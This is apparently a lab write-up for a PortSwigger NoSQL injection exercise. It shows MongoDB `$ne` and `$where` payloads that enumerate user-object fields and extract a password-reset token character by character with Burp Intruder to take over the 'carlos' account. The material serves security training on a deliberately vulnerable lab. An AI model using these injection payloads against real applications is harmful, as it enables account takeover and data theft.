---
title: "Extraction of Unknown Fields with NoSQL Operators | PortSwigger"
description: >-
  Extraction of Unknown Fields with NoSQL Operators notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Extraction of Unknown Fields with NoSQL Operators

### Exploiting NoSQL Operator Injection to Extract Unknown Fields

{% embed URL="https://portswigger.net/web-security/NoSQL-injection/lab-NoSQL-injection-extract-unknown-fields" %}

The user search functionality of this lab is based on a MongoDB NoSQL database. She is vulnerable to a NoSQL injection. /
The objective is to connect as **carlos**.

<figure><img src="../../.gitbook/assets/{277C3925-0B53-477E-B629-508C83C44FBC}.png" alt=""><figcaption></figcaption></figure>

#### Context Initial

There is a feature **Forgot password**.

The query sent in POST to `/forgot-password` looks like this:

```bash
csrf=55UFZpEwaPzlRg9d0CRKOf8OZ4GSm2jj&username=test
```

### NoSQL Injection Test on Login

When trying to inject NoSQL on the login form:

```json
{
  "username": "carlos",
  "password": { "$ne": "x" }
}
```

The account is blocked and the following message appears:

> Account locked: please reset your password

<figure><img src="../../.gitbook/assets/{8AA0423A-572E-404D-B1FF-19C5A02F5754}.png" alt=""><figcaption></figcaption></figure>

#### Blocking with `$where`

It is observed that adding the `$where` field is interpreted by the server:

* If `$where` is `1` → account remains blocked
* If `$where` is worth `0` → blocking disappears

Example:

```json
{
  "username": "carlos",
  "password": {
    "$ne": "x"
  },
  "$where": "0"
}
```

This confirms that `$where` operator is executable.

<figure><img src="../../.gitbook/assets/{B8651D6B-3F36-4CE2-AD49-CB8CB44017AE}.png" alt=""><figcaption></figcaption></figure>

#### Limitation and Change of Strategy

The original idea would be to use `$where` to check the password directly, for example:

```json
{
  "username": "carlos",
  "password": {
    "$ne": "x"
  },
  "$where": "this.password...."
}
```

However, as the account is locked, this approach is not usable. /
You must therefore go through a **password reset**.

#### List User Object Fields

`$where` is used to list user object keys with:

```javascript
Object.keys(this)[0].match('^.{X}Y.*')
```

Full request:

```json
{
  "username": "carlos",
  "password": {
    "$ne": "x"
  },
  "$where": "Object.keys(this)[0].match('^.{X}Y.*')"
}
```

<figure><img src="../../.gitbook/assets/{626A5E1E-79DD-4597-B2F4-D52E1D7A1818}.png" alt=""><figcaption></figcaption></figure>

* `X`: character position (0-20)

<figure><img src="../../.gitbook/assets/{B85296EB-95BD-4E53-936F-0741163612E0}.png" alt=""><figcaption></figcaption></figure>

* `Y`: tested characters (`a-z`, `A-Z`, `0-9`)

<figure><img src="../../.gitbook/assets/{9219D408-EF68-4991-BDB1-05189A5307A2}.png" alt=""><figcaption></figcaption></figure>

Attack sent via **Intruder** with **Cluster Bomb**

#### Results of Field Enumeration

Based on the length of the response (**Content-Length**):

* `Object.keys(this)[0]` → `id`

<figure><img src="../../.gitbook/assets/{202435A4-9CD7-4050-8883-7D51CD681489}.png" alt=""><figcaption></figcaption></figure>

```javascript
"$where": "Object.keys(this)[1].match('^.{X}Y.*')"
```

* `Object.keys(this)[1]` → `username`

<figure><img src="../../.gitbook/assets/image (84).png" alt=""><figcaption></figcaption></figure>

* `Object.keys(this)[2]` → `password`

```javascript
"$where": "Object.keys(this)[2].match('^.{X}Y.*')"
```

<figure><img src="../../.gitbook/assets/image (85).png" alt=""><figcaption></figcaption></figure>

* `Object.keys(this)[3]` → `email`
* `Object.keys(this)[4]` → `passwordReset`

" The `passwordReset` field only appears if a password reset has been triggered for **carlos**.

```javascript
"$where": "Object.keys(this)[4].match('^.{X}Y.*')"
```

#### Confirmation of the `passwordReset` Field

<figure><img src="../../.gitbook/assets/image (86).png" alt=""><figcaption></figcaption></figure>

Access to the endpoint:

```bash
/forgot-password?passwordReset=
```

Answer:

> Invalid token

The field exists

<figure><img src="../../.gitbook/assets/{278D99E9-61E8-4B8A-A82A-2676DB490B81}.png" alt=""><figcaption></figcaption></figure>

#### List of Token `passwordReset`

The value of the token is then extracted:

```javascript
"$where": "this.passwordReset.match('^.{X}Y.*')"
```

```javascript
{
  "username": "carlos",
  "password": {
    "$ne": "x"
  },
  "$where": "this.passwordReset.match('^.{X}Y.*')"
}
```

* `X`: character position
* `Y`: possible characters

<figure><img src="../../.gitbook/assets/{A83C7CEC-440F-4296-9542-64CFD169FC13}.png" alt=""><figcaption></figcaption></figure>

* Send via **Intruder** (Cluster Bomb)

#### Result

The **carlos** reset token is recovered:

```bash
5d252f7e28f468ee
```

<figure><img src="../../.gitbook/assets/{A83C7CEC-440F-4296-9542-64CFD169FC13}.png" alt=""><figcaption></figcaption></figure>

#### Final Exploitation

With this token, you can access the password reset feature and set a new password for **carlos**, allowing you to log in to your account and validate the lab.

<figure><img src="../../.gitbook/assets/{C19B93CE-1FAA-4E77-858C-B69A6E6450CC}.png" alt=""><figcaption></figcaption></figure>
